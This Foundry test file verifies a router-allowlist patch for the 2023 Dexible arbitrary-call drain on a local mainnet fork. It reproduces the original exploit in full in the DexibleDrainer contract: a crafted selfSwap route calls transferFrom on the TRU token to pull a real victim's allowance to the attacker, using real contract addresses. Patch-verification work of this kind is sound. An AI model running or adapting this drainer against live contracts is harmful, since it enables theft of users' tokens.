// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import {TokenTypes, SwapTypes, IDexible} from "./Dexible_exp.sol";

// Patch verification for the Dexible (Feb 2023) arbitrary-call drain.
//
// The fix (patch/fix.diff): SwapHandler.fill() requires every route's `router` to be on
// an `approvedRouters` allowlist (a mapping appended at the end of the DexibleData storage
// struct), managed by the admin multisig through addRouters()/removeRouter(). The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled
// with the on-chain implementation's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the implementation behind the Dexible proxy.
//
// Run offline: _shared/run_poc.sh 2023-02-Dexible_exp --match-path test/Dexible_patch.sol -vv

interface IERC20Lite {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IDexibleAdmin {
    function adminMultiSig() external view returns (address);
    function addRouters(address[] calldata routers) external;
    function removeRouter(address router) external;
}

IERC20Lite constant USDC = IERC20Lite(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20Lite constant TRU = IERC20Lite(0x4C19596f5aAfF459fA38B0f7eD92F11AE6543784);
address constant DEXIBLE = 0xDE62E1b0edAa55aAc5ffBE21984D321706418024; // proxy
address constant DEXIBLE_IMPL = 0x33e690aEa97E4Ef25F0d140F1bf044d663091DAf; // logic behind it
address constant VICTIM = 0x58f5F0684C381fCFC203D77B2BbA468eBb29B098;

/// The attack from test/Dexible_exp.sol (testExploit), moved into its own contract so it
/// can run against both versions. Same calls, same struct values.
contract DexibleDrainer {
    function run() external {
        USDC.approve(DEXIBLE, type(uint256).max);
        uint256 transferAmount = TRU.balanceOf(VICTIM);
        if (TRU.allowance(VICTIM, DEXIBLE) < transferAmount) {
            transferAmount = TRU.allowance(VICTIM, DEXIBLE);
        }
        bytes memory callDatas =
            abi.encodeWithSignature("transferFrom(address,address,uint256)", VICTIM, address(this), transferAmount);
        TokenTypes.TokenAmount memory routeAmounts = TokenTypes.TokenAmount({amount: 0, token: address(TRU)});
        TokenTypes.TokenAmount memory tokenIns = TokenTypes.TokenAmount({amount: 14_403_789, token: address(USDC)});
        TokenTypes.TokenAmount memory tokenOuts = TokenTypes.TokenAmount({amount: 0, token: address(USDC)});
        SwapTypes.RouterRequest[] memory route = new SwapTypes.RouterRequest[](1);
        route[0] = SwapTypes.RouterRequest({
            router: address(TRU),
            spender: DEXIBLE,
            routeAmount: routeAmounts,
            routerData: callDatas
        });
        SwapTypes.SelfSwap memory requests =
            SwapTypes.SelfSwap({feeToken: address(USDC), tokenIn: tokenIns, tokenOut: tokenOuts, routes: route});
        IDexible(DEXIBLE).selfSwap(requests);
    }
}

/// Stand-in DEX for the honest-swap test (the offline fork state holds no real DEX
/// liquidity): pulls `amountIn` of `tokenIn` from the caller and pays `amountOut` of `tokenOut`.
contract MockRouter {
    function swap(IERC20Lite tokenIn, uint256 amountIn, IERC20Lite tokenOut, uint256 amountOut) external {
        require(tokenIn.transferFrom(msg.sender, address(this), amountIn), "pull failed");
        require(tokenOut.transfer(msg.sender, amountOut), "pay failed");
    }
}

contract DexiblePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x33e690aea97e4ef25f0d140f1bf044d663091daf.hex";
    uint256 constant ALLOWANCE = 1_796_093_750_000_000; // victim's TRU allowance to Dexible at the fork block

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_646_022);
        vm.label(address(USDC), "USDC");
        vm.label(address(TRU), "TRU");
        vm.label(DEXIBLE, "Dexible");
        vm.label(DEXIBLE_IMPL, "DexibleImpl");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(DEXIBLE_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // DexibleStorage.DexibleData lives at DEXIBLE_STORAGE_KEY in the proxy; adminMultiSig is
    // its 4th slot (key + 3). The offline fork snapshot does not hold that slot (it reads as
    // zero), so the tests install a stand-in multisig there.
    bytes32 constant DEXIBLE_STORAGE_KEY = 0x949817a987a8e038ef345d3c9d4fd28e49d8e4e09456e57c05a8b2ce2e62866c;

    function _admin() internal returns (address admin) {
        admin = makeAddr("adminMultiSig");
        if (IDexibleAdmin(DEXIBLE).adminMultiSig() != admin) {
            vm.store(DEXIBLE, bytes32(uint256(DEXIBLE_STORAGE_KEY) + 3), bytes32(uint256(uint160(admin))));
            assertEq(IDexibleAdmin(DEXIBLE).adminMultiSig(), admin);
        }
    }

    function _approveRouter(address router) internal {
        address[] memory routers = new address[](1);
        routers[0] = router;
        vm.prank(_admin());
        IDexibleAdmin(DEXIBLE).addRouters(routers);
    }

    function _newDrainer() internal returns (DexibleDrainer drainer) {
        drainer = new DexibleDrainer{salt: bytes32(uint256(0xde1b1e))}();
        deal(address(USDC), address(drainer), 15 * 1e6); // testExploit(): deal(USDC, address(this), 15e6)
    }

    /// Control: the unpatched implementation lets the attacker spend the victim's allowance.
    function test_vulnerable_drainsVictimAllowance() public {
        DexibleDrainer drainer = _newDrainer();
        uint256 victimBefore = TRU.balanceOf(VICTIM);
        assertEq(TRU.allowance(VICTIM, DEXIBLE), ALLOWANCE);

        drainer.run();

        emit log_named_decimal_uint("vulnerable: attacker TRU", TRU.balanceOf(address(drainer)), 8);
        emit log_named_decimal_uint("vulnerable: victim TRU lost", victimBefore - TRU.balanceOf(VICTIM), 8);
        assertEq(TRU.balanceOf(address(drainer)), ALLOWANCE, "attacker receives the victim's TRU");
        assertEq(victimBefore - TRU.balanceOf(VICTIM), ALLOWANCE, "victim loses its whole allowance");
        assertEq(TRU.allowance(VICTIM, DEXIBLE), 0, "allowance spent");
    }

    /// The patched implementation: the same attack reverts before Dexible calls TRU, even with
    /// a real router on the allowlist.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _approveRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D); // e.g. Uniswap V2 router
        DexibleDrainer drainer = _newDrainer();
        uint256 victimBefore = TRU.balanceOf(VICTIM);
        uint256 drainerUsdcBefore = USDC.balanceOf(address(drainer));

        vm.expectRevert(bytes("Router not approved"));
        drainer.run();

        emit log_named_decimal_uint("patched: attacker TRU", TRU.balanceOf(address(drainer)), 8);
        emit log_named_decimal_uint("patched: victim TRU", TRU.balanceOf(VICTIM), 8);
        emit log_named_decimal_uint("patched: victim allowance to Dexible", TRU.allowance(VICTIM, DEXIBLE), 8);
        assertEq(TRU.balanceOf(address(drainer)), 0, "attacker gets no TRU");
        assertEq(TRU.balanceOf(VICTIM), victimBefore, "victim keeps its TRU");
        assertEq(TRU.allowance(VICTIM, DEXIBLE), ALLOWANCE, "victim allowance untouched");
        assertEq(USDC.balanceOf(address(drainer)), drainerUsdcBefore, "whole selfSwap rolled back");
    }

    /// The patched implementation still swaps for an honest trader through an approved router.
    function test_patched_selfSwapThroughApprovedRouter() public {
        _applyPatch();
        MockRouter router = new MockRouter();
        _approveRouter(address(router));

        address alice = makeAddr("alice");
        uint256 amountIn = 1_000e6; // USDC
        uint256 routed = 990e6; // USDC sent to the router; the rest covers Dexible's fees
        uint256 amountOut = 10_000e8; // TRU paid by the router
        deal(address(USDC), alice, amountIn);
        deal(address(TRU), address(router), amountOut);

        SwapTypes.RouterRequest[] memory route = new SwapTypes.RouterRequest[](1);
        route[0] = SwapTypes.RouterRequest({
            router: address(router),
            spender: address(router),
            routeAmount: TokenTypes.TokenAmount({amount: uint112(routed), token: address(USDC)}),
            routerData: abi.encodeCall(MockRouter.swap, (USDC, routed, TRU, amountOut))
        });
        SwapTypes.SelfSwap memory req = SwapTypes.SelfSwap({
            feeToken: address(USDC),
            tokenIn: TokenTypes.TokenAmount({amount: uint112(amountIn), token: address(USDC)}),
            tokenOut: TokenTypes.TokenAmount({amount: uint112(amountOut), token: address(TRU)}),
            routes: route
        });

        vm.startPrank(alice);
        USDC.approve(DEXIBLE, type(uint256).max);
        IDexible(DEXIBLE).selfSwap(req);
        vm.stopPrank();

        uint256 spent = amountIn - USDC.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice TRU received", TRU.balanceOf(alice), 8);
        emit log_named_decimal_uint("patched: alice USDC spent (route + fees)", spent, 6);
        assertEq(TRU.balanceOf(alice), amountOut, "trader receives the swap output");
        assertEq(USDC.balanceOf(address(router)), routed, "router received the routed input");
        assertGt(spent, routed, "fees charged on top of the routed input");
        assertLe(spent, amountIn, "never more than tokenIn.amount");
    }

    /// Only the admin multisig can change the allowlist; removing a router blocks it again.
    function test_patched_onlyAdminManagesRouters() public {
        _applyPatch();
        _admin();
        address[] memory routers = new address[](1);
        routers[0] = address(TRU);

        vm.prank(makeAddr("attacker"));
        vm.expectRevert(bytes("Unauthorized"));
        IDexibleAdmin(DEXIBLE).addRouters(routers);

        vm.prank(makeAddr("attacker"));
        vm.expectRevert(bytes("Unauthorized"));
        IDexibleAdmin(DEXIBLE).removeRouter(address(TRU));

        MockRouter router = new MockRouter();
        _approveRouter(address(router));
        vm.prank(_admin());
        IDexibleAdmin(DEXIBLE).removeRouter(address(router));

        // a route through the removed router is rejected again
        SwapTypes.RouterRequest[] memory route = new SwapTypes.RouterRequest[](1);
        route[0] = SwapTypes.RouterRequest({
            router: address(router),
            spender: address(router),
            routeAmount: TokenTypes.TokenAmount({amount: 0, token: address(USDC)}),
            routerData: ""
        });
        SwapTypes.SelfSwap memory req = SwapTypes.SelfSwap({
            feeToken: address(USDC),
            tokenIn: TokenTypes.TokenAmount({amount: 1e6, token: address(USDC)}),
            tokenOut: TokenTypes.TokenAmount({amount: 0, token: address(USDC)}),
            routes: route
        });
        vm.expectRevert(bytes("Router not approved"));
        IDexible(DEXIBLE).selfSwap(req);
    }
}
